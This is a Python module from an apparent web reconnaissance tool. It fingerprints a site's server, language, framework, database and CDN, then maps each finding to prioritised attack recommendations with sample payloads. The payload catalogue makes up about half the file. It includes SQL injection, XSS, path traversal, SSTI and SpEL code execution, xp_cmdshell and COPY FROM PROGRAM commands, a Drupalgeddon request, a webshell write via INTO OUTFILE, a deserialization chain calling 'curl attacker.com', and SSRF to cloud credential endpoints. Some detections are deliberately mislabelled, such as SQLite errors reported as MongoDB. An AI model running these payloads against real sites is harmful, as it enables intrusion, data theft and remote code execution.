"""
Pa55ive - Technology Stack Detector
Fingerprints the tech stack from HTTP headers, cookies, and response body.
Returns detected technologies and prioritised attack recommendations.
"""

import re
from typing import TypedDict

# ---------------------------------------------------------------------------
# Data model
# ---------------------------------------------------------------------------

class StackHit(TypedDict):
    tech:       str
    category:   str   # server | language | framework | cms | db | waf | cdn | js_lib
    confidence: str   # high | medium
    evidence:   str   # what triggered the detection


class AttackRec(TypedDict):
    attack:   str
    why:      str
    priority: str   # high | medium | low
    sample:   str   # example payload / test idea


# ---------------------------------------------------------------------------
# Attack recommendation map
# ---------------------------------------------------------------------------

ATTACK_MAP: dict[str, list[AttackRec]] = {
    "PHP": [
        {"attack": "SQL Injection",              "priority": "high",   "why": "mysql_query/PDO string concat still common",           "sample": "' OR 1=1-- -  |  ' AND SLEEP(5)-- -"},
        {"attack": "XSS",                        "priority": "high",   "why": "Raw echo without htmlspecialchars()",                  "sample": "<script>alert(1)</script>  |  \"><img src=x onerror=alert(1)>"},
        {"attack": "LFI / Path Traversal",       "priority": "high",   "why": "include($page), require($file) patterns",             "sample": "?page=../../../../etc/passwd  |  ?file=....//....//etc/passwd"},
        {"attack": "Command Injection",          "priority": "medium", "why": "system(), exec(), shell_exec() with user input",       "sample": "| id  ;id  `id`  $(id)"},
        {"attack": "Type Juggling",              "priority": "medium", "why": "== comparison: '0e...' MD5 hash bypass, 0=='admin'",   "sample": "password=240610708  (MD5='0e...')"},
        {"attack": "Insecure Deserialization",   "priority": "medium", "why": "unserialize() on cookies/POST — PHP object injection", "sample": "Generate with phpggc gadget chains"},
    ],
    "ASP.NET": [
        {"attack": "SQL Injection (MSSQL)",      "priority": "high",   "why": "MSSQL WAITFOR DELAY, xp_cmdshell possible",           "sample": "'; WAITFOR DELAY '0:0:5'--  |  ' AND 1=CONVERT(int,@@version)--"},
        {"attack": "XXE",                        "priority": "high",   "why": "XmlDocument without XmlResolver=null",                "sample": "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>"},
        {"attack": "ViewState Deserialization",  "priority": "medium", "why": "Unvalidated __VIEWSTATE if MachineKey exposed",        "sample": "ysoserial.net -g TypeConfuseDelegate -f LosFormatter"},
        {"attack": "CSRF Bypass",                "priority": "medium", "why": "SameSite=None or missing token on state-changing ops", "sample": "Host: victim.com  Origin: evil.com  (check CORS + CSRF token validation)"},
        {"attack": "HTTP Request Smuggling",     "priority": "low",    "why": "IIS/ASP.NET + reverse proxy inconsistencies",         "sample": "TE.CL or CL.TE with desync payload via Turbo Intruder"},
    ],
    "Java": [
        {"attack": "XXE",                        "priority": "high",   "why": "DocumentBuilder/SAXParser default config allows DTDs", "sample": "<!ENTITY xxe SYSTEM \"file:///etc/passwd\">"},
        {"attack": "Deserialization (RCE)",      "priority": "high",   "why": "Java deserialization gadget chains (Commons-Collections, Spring)", "sample": "ysoserial CommonsCollections6 'curl attacker.com'"},
        {"attack": "SSTI (Freemarker/Velocity)", "priority": "high",   "why": "Template engines used in email/report generation",     "sample": "${\"freemarker.template.utility.Execute\"?new()(\"id\")}"},
        {"attack": "Spring Path Confusion",      "priority": "medium", "why": "/admin vs /admin/ vs /admin;x=1 bypass Spring Security","sample": "/admin;jsessionid=x  |  /admin/./  |  /admin%0a"},
        {"attack": "SSRF",                       "priority": "medium", "why": "URL-fetching common in Java enterprise apps",          "sample": "?url=http://169.254.169.254/latest/meta-data/"},
        {"attack": "SQL Injection (JDBC)",       "priority": "medium", "why": "Statement vs PreparedStatement, HQL ${} injection",   "sample": "' OR '1'='1  |  #{param} is safe, ${param} in MyBatis is injectable"},
    ],
    "Ruby on Rails": [
        {"attack": "Mass Assignment",            "priority": "high",   "why": "params.permit() bypass or missing strong_params",     "sample": "POST with extra hidden params: &user[role]=admin  &user[is_admin]=1"},
        {"attack": "SQL Injection",              "priority": "high",   "why": ".where(\"role = '#{params[:role]}'\") string interp",  "sample": "' OR 1=1--  |  ' UNION SELECT null,null,null--"},
        {"attack": "SSTI (ERB)",                 "priority": "medium", "why": "ERB.new(user_input).result — template eval",          "sample": "<%= 7*7 %>  |  <%= `id` %>"},
        {"attack": "IDOR",                       "priority": "medium", "why": "find() without ownership check is common in Rails",   "sample": "PATCH /users/2/profile  (with your account session)"},
        {"attack": "CSRF",                       "priority": "low",    "why": "protect_from_forgery skipped on API endpoints",       "sample": "State-changing GET request with CSRF token missing"},
    ],
    "Django": [
        {"attack": "SSTI",                       "priority": "high",   "why": "mark_safe() / Template(user_input).render()",         "sample": "{{7*7}}  |  {% debug %}  |  {{settings.SECRET_KEY}}"},
        {"attack": "SSRF",                       "priority": "high",   "why": "requests.get(url) with user-controlled URL",          "sample": "?url=http://169.254.169.254/  |  ?url=http://internal-host/"},
        {"attack": "Open Redirect",              "priority": "medium", "why": "redirect(request.GET['next']) without validation",    "sample": "?next=https://evil.com  |  ?next=//evil.com"},
        {"attack": "SQL Injection",              "priority": "low",    "why": ".raw() / .extra() bypasses ORM parameterization",     "sample": "Only if app uses raw SQL — check for %s vs %( format strings"},
    ],
    "Flask": [
        {"attack": "SSTI (Jinja2)",              "priority": "high",   "why": "render_template_string(user_input) is common mistake","sample": "{{7*7}}  |  {{config}}  |  {{''.__class__.__mro__[1].__subclasses__()}}"},
        {"attack": "SSRF",                       "priority": "high",   "why": "requests.get(url) with user-controlled URL parameter","sample": "?url=http://169.254.169.254/latest/meta-data/iam/"},
        {"attack": "Path Traversal",             "priority": "medium", "why": "send_file(filename) without sanitization",            "sample": "?file=../../../../etc/passwd  |  ?path=../secret.txt"},
        {"attack": "Debug Mode RCE",             "priority": "high",   "why": "FLASK_DEBUG=1 exposes Werkzeug debugger with PIN",   "sample": "Access /__debugger__ — extract PIN from Werkzeug error page"},
    ],
    "Node.js": [
        {"attack": "Prototype Pollution",        "priority": "high",   "why": "_.merge / deepmerge without prototype check",        "sample": "JSON: {\"__proto__\":{\"isAdmin\":true}}  |  ?__proto__[admin]=1"},
        {"attack": "Command Injection",          "priority": "high",   "why": "child_process.exec(cmd, {shell:true}) with user input","sample": "| id  ;id  $(id)  `id`"},
        {"attack": "Path Traversal",             "priority": "high",   "why": "res.sendFile(req.params.file) without sanitization",  "sample": "../../etc/passwd  |  ..%2F..%2Fetc%2Fpasswd"},
        {"attack": "NoSQL Injection (MongoDB)",  "priority": "medium", "why": "find({user: req.body.user}) without type checking",   "sample": "{\"user\":{\"$gt\":\"\"}}  |  {\"user\":{\"$regex\":\".*\"}}"},
        {"attack": "ReDoS",                      "priority": "low",    "why": "Evil regex with backtracking on user input",          "sample": "Long input matching partial regex: 'aaaaaaaaaaaaaaaaaaa!'"},
    ],
    "WordPress": [
        {"attack": "XSS (Plugin/Theme)",         "priority": "high",   "why": "Plugins rarely sanitize properly, huge attack surface","sample": "Search forms, comment fields, custom meta boxes"},
        {"attack": "SQL Injection (wpdb)",       "priority": "high",   "why": "$wpdb->query() without $wpdb->prepare()",            "sample": "' AND SLEEP(5)--  |  1 UNION SELECT user_pass FROM wp_users--"},
        {"attack": "Unrestricted File Upload",   "priority": "high",   "why": "Media upload allows PHP via Content-Type bypass",     "sample": "Upload .php file with image Content-Type header"},
        {"attack": "User Enumeration",           "priority": "medium", "why": "?author=1 redirects to /author/admin username",       "sample": "GET /?author=1  (check Location header for username)"},
        {"attack": "XML-RPC Brute Force",        "priority": "medium", "why": "xmlrpc.php allows unlimited login attempts",          "sample": "POST /xmlrpc.php  <methodCall><methodName>wp.getUsersBlogs</methodName>..."},
    ],
    "Laravel": [
        {"attack": "Mass Assignment",            "priority": "high",   "why": "$guarded = [] or missing $fillable protection",       "sample": "POST with &is_admin=1  &role=admin  &verified=true"},
        {"attack": "SQL Injection",              "priority": "medium", "why": "DB::select(\"SELECT ... $request->input\") raw queries","sample": "' OR 1=1--  (only if app uses raw queries, Eloquent is safe)"},
        {"attack": "Debug Mode RCE",             "priority": "high",   "why": "APP_DEBUG=true exposes full stack traces + env vars", "sample": "Trigger error — check for APP_KEY, DB credentials in stack trace"},
        {"attack": "Cookie Forgery",             "priority": "medium", "why": "Session cookie encrypted with APP_KEY — if leaked, forge any session","sample": "Use APP_KEY to forge session cookie with admin privileges"},
    ],
    "Spring": [
        {"attack": "Spring Boot Actuator",       "priority": "high",   "why": "/actuator/env, /actuator/mappings exposed without auth","sample": "GET /actuator  /actuator/env  /actuator/heapdump  /actuator/trace"},
        {"attack": "SpEL Injection",             "priority": "high",   "why": "@Value annotation or SpEL in input — #{7*7}",         "sample": "#{T(java.lang.Runtime).getRuntime().exec('id')}"},
        {"attack": "Spring Path Confusion",      "priority": "high",   "why": "Mismatch between Spring Security and Servlet path matching","sample": "/admin;x=1  /admin/  /ADMIN  /admin%0a  /admin%09"},
        {"attack": "Mass Assignment",            "priority": "medium", "why": "@ModelAttribute without @JsonIgnore on sensitive fields","sample": "POST with &role=admin  &accountNonLocked=true"},
    ],
    "Express": [
        {"attack": "Path Traversal",             "priority": "high",   "why": "express.static without proper path normalization",    "sample": "/static../etc/passwd  |  /%2e%2e/sensitive"},
        {"attack": "Prototype Pollution",        "priority": "high",   "why": "Body-parser + Lodash merge without prototype check",  "sample": "POST JSON: {\"__proto__\":{\"admin\":true}}"},
        {"attack": "NoSQL Injection",            "priority": "medium", "why": "mongoose.find({[req.body.field]: req.body.value})",   "sample": "{\"$gt\":\"\"}  |  {\"$where\":\"function(){return true}\"}"},
        {"attack": "Open Redirect",              "priority": "medium", "why": "res.redirect(req.query.url) without validation",     "sample": "?url=//evil.com  |  ?redirect=https://attacker.com"},
    ],
    "MySQL": [
        {"attack": "UNION-based SQLi",           "priority": "high",   "why": "UNION SELECT null,null... to extract data",           "sample": "' UNION SELECT null,user(),null-- -"},
        {"attack": "Error-based SQLi",           "priority": "high",   "why": "extractvalue() / updatexml() leaks data in errors",   "sample": "' AND extractvalue(1,concat(0x7e,(SELECT user())))-- -"},
        {"attack": "Time-based Blind SQLi",      "priority": "high",   "why": "SLEEP() reliable on MySQL",                          "sample": "' AND SLEEP(5)-- -  |  '+AND+(SELECT+5990+FROM+(SELECT(SLEEP(5)))x)-- -"},
        {"attack": "Out-of-band (INTO OUTFILE)", "priority": "low",    "why": "Write webshell if FILE privilege granted",            "sample": "' UNION SELECT '' INTO OUTFILE '/var/www/html/shell.php'-- -"},
    ],
    "MSSQL": [
        {"attack": "Time-based Blind SQLi",      "priority": "high",   "why": "WAITFOR DELAY is reliable on MSSQL",                 "sample": "'; WAITFOR DELAY '0:0:5'--  |  1; IF(1=1) WAITFOR DELAY '0:0:5'--"},
        {"attack": "Error-based SQLi",           "priority": "high",   "why": "CONVERT/CAST data type mismatch reveals data",        "sample": "' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects))--"},
        {"attack": "Stacked Queries",            "priority": "medium", "why": "MSSQL supports multiple statements via semicolon",    "sample": "'; INSERT INTO users VALUES ('hacked','hacked')--"},
        {"attack": "xp_cmdshell RCE",            "priority": "high",   "why": "If sysadmin — exec OS commands via xp_cmdshell",      "sample": "'; EXEC xp_cmdshell 'whoami'--  (if enabled)"},
    ],
    "PostgreSQL": [
        {"attack": "Time-based Blind SQLi",      "priority": "high",   "why": "pg_sleep() is reliable on PostgreSQL",               "sample": "'; SELECT pg_sleep(5)--  |  1; SELECT 1 FROM pg_sleep(5)--"},
        {"attack": "Error-based SQLi",           "priority": "high",   "why": "CAST raises type mismatch errors with data",          "sample": "' AND CAST((SELECT version()) AS INT)--"},
        {"attack": "COPY TO/FROM (RCE)",         "priority": "medium", "why": "COPY FROM PROGRAM executes OS commands if superuser", "sample": "'; COPY cmd_exec FROM PROGRAM 'id'; SELECT * FROM cmd_exec--"},
        {"attack": "Dollar Quoting Bypass",      "priority": "low",    "why": "Bypass WAF quote filtering with $$string$$ syntax",   "sample": "$$'; SELECT pg_sleep(5)--$$"},
    ],
    "Oracle": [
        {"attack": "Time-based Blind SQLi",      "priority": "high",   "why": "DBMS_PIPE.RECEIVE_MESSAGE for timing",                "sample": "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--"},
        {"attack": "Error-based SQLi",           "priority": "high",   "why": "TO_NUMBER, UTL_INADDR expose data in errors",         "sample": "' AND 1=TO_NUMBER((SELECT user FROM dual))--"},
        {"attack": "UNION SQLi",                 "priority": "medium", "why": "Oracle UNION requires matching column count",         "sample": "' UNION SELECT null,null FROM dual--"},
    ],
    "MongoDB": [
        {"attack": "NoSQL Injection",            "priority": "high",   "why": "find() on unsanitized input allows operator injection","sample": "{\"$gt\":\"\"}  |  {\"$ne\":null}  |  {\"$where\":\"1==1\"}"},
        {"attack": "Mass Assignment",            "priority": "medium", "why": "Document update with $set on all user-supplied keys", "sample": "POST body with &admin=true &__proto__[admin]=true"},
    ],
    "Apache": [
        {"attack": "Path Traversal",             "priority": "high",   "why": "mod_rewrite rules may allow ../ bypass",             "sample": "/scripts..%2F..%2Fetc%2Fpasswd  |  /%2e%2e/etc/passwd"},
        {"attack": "403 Bypass (verb tamper)",   "priority": "medium", "why": "Limit directive only restricts some HTTP methods",    "sample": "Use TRACE, TRACK, or arbitrary method on restricted path"},
        {"attack": "mod_negotiation (.hidden)",  "priority": "low",    "why": "Content negotiation reveals hidden file names",       "sample": "GET /.DS_Store  GET /.git/HEAD  GET /backup.zip"},
    ],
    "Nginx": [
        {"attack": "Alias Path Traversal",       "priority": "high",   "why": "location /static { alias /files/ } → /static../",     "sample": "GET /static../ → fetches /files/../ (parent directory)"},
        {"attack": "403 Bypass (path tricks)",   "priority": "medium", "why": "Proxy_pass + location block normalization differs",   "sample": "/admin%2F  //admin/  /admin/.  /admin%09"},
        {"attack": "SSRF via proxy_pass",        "priority": "medium", "why": "Internal proxy_pass exposed via parameter injection", "sample": "If nginx proxies ?url= or similar — test internal services"},
    ],
    "IIS": [
        {"attack": "Short Filename Enum (8.3)",  "priority": "medium", "why": "Windows 8.3 filenames leaked via IIS 404 timing",     "sample": "GET /secret~1.asp  → reveals secret_file.aspx exists"},
        {"attack": "403 Bypass (case insensitive)","priority":"high",  "why": "Windows FS is case-insensitive — /Admin bypasses /admin block","sample": "/Admin  /ADMIN  /AdMiN  (if .htaccess/nginx blocks /admin)"},
        {"attack": "Verb Tampering",             "priority": "medium", "why": "IIS processes all HTTP verbs unless explicitly blocked","sample": "Use CONNECT, PROPFIND, or custom verb on restricted path"},
    ],
    "Cloudflare": [
        {"attack": "Origin IP Discovery",        "priority": "high",   "why": "WAF bypassed by connecting directly to origin IP",    "sample": "Shodan: ssl:target.com  |  censys.io  |  historicaldns.com  |  crimeflare.org"},
        {"attack": "Cache Poisoning",            "priority": "medium", "why": "Unkeyed headers can poison cached responses",         "sample": "X-Forwarded-Host: evil.com  |  X-Original-URL: /admin"},
        {"attack": "WAF Bypass (encoding)",      "priority": "medium", "why": "Cloudflare may miss encoded variants of payloads",   "sample": "<scRipt>alert(1)</sCript>  |  \\x3cscript\\x3e  |  uni\\x0dcode"},
    ],
    "AWS": [
        {"attack": "SSRF → IMDSv1",              "priority": "high",   "why": "169.254.169.254 returns IAM credentials if SSRFable", "sample": "?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"},
        {"attack": "S3 Bucket Takeover",         "priority": "medium", "why": "Dangling CNAME pointing to unclaimed S3 bucket",      "sample": "If NXDOMAIN/404 from an S3-hosted subdomain — register the bucket"},
        {"attack": "Cognito JWT Bypass",         "priority": "medium", "why": "kid header manipulation or 'none' algorithm",        "sample": "Modify JWT header to 'alg':'none'  |  tamper kid to external URL"},
    ],
    "GraphQL": [
        {"attack": "Introspection Query",        "priority": "high",   "why": "Full schema dump via __schema — maps all endpoints",  "sample": "{__schema{types{name fields{name}}}}"},
        {"attack": "Batching / Alias Abuse",     "priority": "medium", "why": "Batch unlimited queries in one request — bypass rate limit","sample": "[{\"query\":\"mutation{login}\"},{\"query\":\"mutation{login}\"}]"},
        {"attack": "Field Suggestion Enum",      "priority": "medium", "why": "Typo correction reveals hidden field names",          "sample": "Query a field that almost matches — GraphQL suggests real name"},
        {"attack": "IDOR via GraphQL",           "priority": "high",   "why": "Direct object references in query args without auth check","sample": "{user(id:2){email password}}  |  {order(id:1001){total items}}"},
    ],
    "jQuery": [
        {"attack": "XSS via .html()/.append()",  "priority": "high",   "why": ".html(userdata) renders HTML — XSS if user-controlled","sample": "Inject: <img src=x onerror=alert(1)> into any reflected value"},
        {"attack": "Prototype Pollution",        "priority": "medium", "why": "jQuery < 3.4.0 — $.extend(true,...) on user input",   "sample": "{\"__proto__\":{\"isAdmin\":true}}  in AJAX request body"},
    ],
    "AngularJS": [
        {"attack": "Template Injection (sandbox escape)", "priority": "high", "why": "AngularJS 1.x sandbox has documented escapes",   "sample": "{{constructor.constructor('alert(1)')()}}"},
        {"attack": "XSS via ng-bind-html",       "priority": "high",   "why": "$sce.trustAsHtml() bypasses Angular sanitization",    "sample": "Inject <img src=x onerror=alert(1)> where HTML binding used"},
    ],
    "Drupal": [
        {"attack": "SQL Injection",              "priority": "high",   "why": "Drupalgeddon (SA-CORE-2014-005) — still unpatched on old sites","sample": "?q=node&destination=node?q[%23post_render][]=passthru%26q[%23type]=markup%26q[%23markup]=id"},
        {"attack": "RCE via PHP Filter",         "priority": "high",   "why": "PHP filter module enabled — arbitrary PHP in content", "sample": "Enable PHP filter, create node with <?php system('id') ?>"},
    ],
    "Joomla": [
        {"attack": "SQL Injection",              "priority": "high",   "why": "Component-level SQLi very common in Joomla ecosystem", "sample": "index.php?option=com_X&view=Y&id=1' AND SLEEP(5)--"},
        {"attack": "XSS in components",          "priority": "high",   "why": "Third-party components rarely sanitize output",        "sample": "index.php?option=com_X&search=<script>alert(1)</script>"},
    ],
}

# ---------------------------------------------------------------------------
# Detection rules
# ---------------------------------------------------------------------------

# Each rule: (category, tech, confidence, header_key_or_None, header_pattern, cookie_pattern, body_pattern)
# Any non-None patterns that match trigger the detection.

def _norm_headers(headers: dict) -> dict[str, str]:
    """Lowercase all header keys."""
    return {k.lower(): v for k, v in headers.items()}

def _cookie_names(headers: dict) -> set[str]:
    """Extract all cookie names from Set-Cookie headers."""
    names: set[str] = set()
    for k, v in headers.items():
        if k.lower() == "set-cookie":
            name = v.split("=")[0].strip().lower()
            names.add(name)
    return names


def detect_stack(record: dict) -> list[StackHit]:
    """
    Analyse a single traffic record and return a list of StackHit detections.
    record must have: response_headers (dict), request_headers (dict),
                      response_body (str), url (str)
    """
    hits: list[StackHit] = []
    seen: set[str] = set()

    rh   = _norm_headers(record.get("response_headers") or {})
    body = (record.get("response_body") or "")[:20000]
    cookies = _cookie_names(record.get("response_headers") or {})

    def _add(tech: str, cat: str, conf: str, evidence: str) -> None:
        if tech not in seen:
            seen.add(tech)
            hits.append({"tech": tech, "category": cat, "confidence": conf, "evidence": evidence})

    # ── Server header ────────────────────────────────────────────────────────
    server = rh.get("server", "")
    if re.search(r'\bapache\b', server, re.I):
        _add("Apache", "server", "high", f"Server: {server}")
    if re.search(r'\bnginx\b', server, re.I):
        _add("Nginx", "server", "high", f"Server: {server}")
    if re.search(r'\biis\b|microsoft-iis', server, re.I):
        _add("IIS", "server", "high", f"Server: {server}")
    if re.search(r'\blighttpd\b', server, re.I):
        _add("Apache", "server", "medium", f"Server: {server}")  # similar vulns
    if re.search(r'\bcaddy\b', server, re.I):
        _add("Nginx", "server", "medium", f"Server: {server}")

    # ── X-Powered-By ─────────────────────────────────────────────────────────
    xpb = rh.get("x-powered-by", "")
    if re.search(r'\bphp\b', xpb, re.I):
        _add("PHP", "language", "high", f"X-Powered-By: {xpb}")
    if re.search(r'asp\.net', xpb, re.I):
        _add("ASP.NET", "language", "high", f"X-Powered-By: {xpb}")
    if re.search(r'\bexpress\b', xpb, re.I):
        _add("Express", "framework", "high", f"X-Powered-By: {xpb}")
        _add("Node.js", "language", "high", f"X-Powered-By: {xpb}")
    if re.search(r'\bnext\.?js\b', xpb, re.I):
        _add("Node.js", "language", "high", f"X-Powered-By: {xpb}")

    # ── .NET-specific headers ─────────────────────────────────────────────────
    if rh.get("x-aspnet-version") or rh.get("x-aspnetmvc-version"):
        _add("ASP.NET", "language", "high", "X-AspNet-Version header present")

    # ── Cookies ───────────────────────────────────────────────────────────────
    if "phpsessid" in cookies:
        _add("PHP", "language", "high", "PHPSESSID cookie")
    if "jsessionid" in cookies:
        _add("Java", "language", "high", "JSESSIONID cookie")
    if "asp.net_sessionid" in cookies or ".aspxauth" in cookies:
        _add("ASP.NET", "language", "high", "ASP.NET session cookie")
    if "csrftoken" in cookies or "sessionid" in cookies:
        _add("Django", "framework", "medium", "Django-style csrftoken/sessionid cookies")
        _add("Python", "language", "medium", "Django cookies detected")
    if "_rails_session" in cookies or "rack.session" in cookies:
        _add("Ruby on Rails", "framework", "high", "_rails_session cookie")
    if "laravel_session" in cookies or "xsrf-token" in cookies:
        _add("Laravel", "framework", "high", "laravel_session / XSRF-TOKEN cookie")
        _add("PHP", "language", "high", "Laravel cookie → PHP")
    if "ci_session" in cookies:
        _add("PHP", "language", "high", "CodeIgniter ci_session cookie → PHP")
    if "wordpress_logged_in" in cookies or "wordpress_test_cookie" in cookies:
        _add("WordPress", "cms", "high", "WordPress cookie")
        _add("PHP", "language", "high", "WordPress → PHP")
    if "drupal" in cookies or "sess_" in cookies:
        _add("Drupal", "cms", "medium", "Drupal-style session cookie")
        _add("PHP", "language", "medium", "Drupal → PHP")

    # ── CDN / WAF headers ─────────────────────────────────────────────────────
    if rh.get("cf-ray") or rh.get("cf-cache-status"):
        _add("Cloudflare", "cdn", "high", "CF-Ray / CF-Cache-Status header")
    if rh.get("x-sucuri-id") or rh.get("x-sucuri-cache"):
        _add("Cloudflare", "waf", "high", "Sucuri WAF header")  # same bypass technique
    if rh.get("x-amz-request-id") or rh.get("x-amz-id-2"):
        _add("AWS", "cloud", "high", "AWS S3 / CloudFront header")
    if re.search(r'awselb|amazonaws', server, re.I):
        _add("AWS", "cloud", "high", f"Server: {server}")
    if rh.get("x-cache") and re.search(r'akamai', rh.get("x-cache", ""), re.I):
        _add("Cloudflare", "waf", "medium", "Akamai cache header — treat as WAF-protected")

    # ── HTML body patterns ────────────────────────────────────────────────────
    if re.search(r'wp-content/|wp-includes/|wp-json/', body, re.I):
        _add("WordPress", "cms", "high", "wp-content/wp-includes in body")
        _add("PHP", "language", "high", "WordPress → PHP")
        _add("MySQL", "db", "medium", "WordPress default DB is MySQL")
    if re.search(r'drupal\.settings|sites/all/modules|drupal\.js', body, re.I):
        _add("Drupal", "cms", "high", "Drupal JS settings in body")
        _add("PHP", "language", "high", "Drupal → PHP")
    if re.search(r'joomla|com_content|com_users|/media/jui/', body, re.I):
        _add("Joomla", "cms", "high", "Joomla component reference in body")
        _add("PHP", "language", "high", "Joomla → PHP")
    if re.search(r'__VIEWSTATE|__EVENTVALIDATION|WebResource\.axd', body):
        _add("ASP.NET", "language", "high", "__VIEWSTATE in body (WebForms)")
    if re.search(r'ng-version|angular\.js|ng-app|ng-controller', body, re.I):
        _add("AngularJS", "js_lib", "high" if re.search(r'angular\.js', body, re.I) else "medium", "AngularJS attribute in body")
    if re.search(r'"react"|react-dom|__NEXT_DATA__|_next/static/', body):
        _add("React", "js_lib", "medium", "React/Next.js in body")
        _add("Node.js", "language", "medium", "React/Next.js → likely Node.js")
    if re.search(r'vue\.js|v-bind:|v-model:|v-if=|vue-router', body, re.I):
        _add("Node.js", "language", "medium", "Vue.js detected → likely Node.js")
    if re.search(r'jquery[./]|jquery\.min\.js', body, re.I):
        _add("jQuery", "js_lib", "high", "jQuery referenced in body")
    if re.search(r'graphql|__schema\b|__typename', body, re.I):
        _add("GraphQL", "api", "medium", "GraphQL schema reference in body")

    # ── DB detection from error messages ──────────────────────────────────────
    if re.search(r'mysql_fetch|you have an error in your sql syntax|mysqli_', body, re.I):
        _add("MySQL", "db", "high", "MySQL error message in response")
        _add("PHP", "language", "high", "MySQL error → likely PHP")
    if re.search(r'pg_query|psqlexception|postgresql error', body, re.I):
        _add("PostgreSQL", "db", "high", "PostgreSQL error in response")
    if re.search(r'ora-\d{5}|quoted string not properly terminated', body, re.I):
        _add("Oracle", "db", "high", "Oracle error message in response")
    if re.search(r'microsoft ole db|sqlserver|incorrect syntax near', body, re.I):
        _add("MSSQL", "db", "high", "MSSQL error in response")
        _add("ASP.NET", "language", "medium", "MSSQL → likely .NET or classic ASP")
    if re.search(r'sqlite3::|sqlite_error|no such table:', body, re.I):
        _add("MongoDB", "db", "medium", "SQLite error in response")  # keeping in ATTACK_MAP as NoSQL variant
    if re.search(r'mongoerror|mongoclient|mongo connection', body, re.I):
        _add("MongoDB", "db", "high", "MongoDB error in response")
        _add("Node.js", "language", "medium", "MongoDB → likely Node.js/Express")

    # ── Framework-specific indicators ─────────────────────────────────────────
    if re.search(r'"X-Frame-Options".*django|csrfmiddlewaretoken', body, re.I):
        _add("Django", "framework", "medium", "Django CSRF middleware token in body")
        _add("Python", "language", "medium", "Django → Python")
    if re.search(r'Symfony|Twig|_token.*Symfony', body, re.I):
        _add("PHP", "language", "medium", "Symfony/Twig reference in body")
    if re.search(r'Powered by Jira|Confluence|Atlassian', body, re.I):
        _add("Java", "language", "high", "Atlassian product (Java)")
    if re.search(r'spring framework|whitelabel error page|this application has no explicit', body, re.I):
        _add("Spring", "framework", "high", "Spring Boot Whitelabel error page")
        _add("Java", "language", "high", "Spring → Java")
    if re.search(r'tomcat|apache tomcat|coyote', body, re.I):
        _add("Java", "language", "high", "Apache Tomcat error page")
    if re.search(r'werkzeug|flask debugger|from flask import', body, re.I):
        _add("Flask", "framework", "high", "Werkzeug/Flask reference in body")
        _add("Python", "language", "high", "Flask → Python")
    if re.search(r'rails|ruby on rails|actionpack|activesupport', body, re.I):
        _add("Ruby on Rails", "framework", "high", "Rails reference in body")
    if re.search(r'laravel|illuminate\\|mix-manifest\.json', body, re.I):
        _add("Laravel", "framework", "high", "Laravel reference in body")
        _add("PHP", "language", "high", "Laravel → PHP")

    return hits


def get_recommendations(hits: list[StackHit]) -> list[AttackRec]:
    """
    Given a list of StackHit detections, return a deduplicated, priority-sorted
    list of attack recommendations.
    """
    recs: list[AttackRec] = []
    seen: set[str] = set()
    priority_order = {"high": 0, "medium": 1, "low": 2}

    for hit in hits:
        for rec in ATTACK_MAP.get(hit["tech"], []):
            key = rec["attack"]
            if key not in seen:
                seen.add(key)
                recs.append(rec)

    recs.sort(key=lambda r: priority_order.get(r["priority"], 9))
    return recs
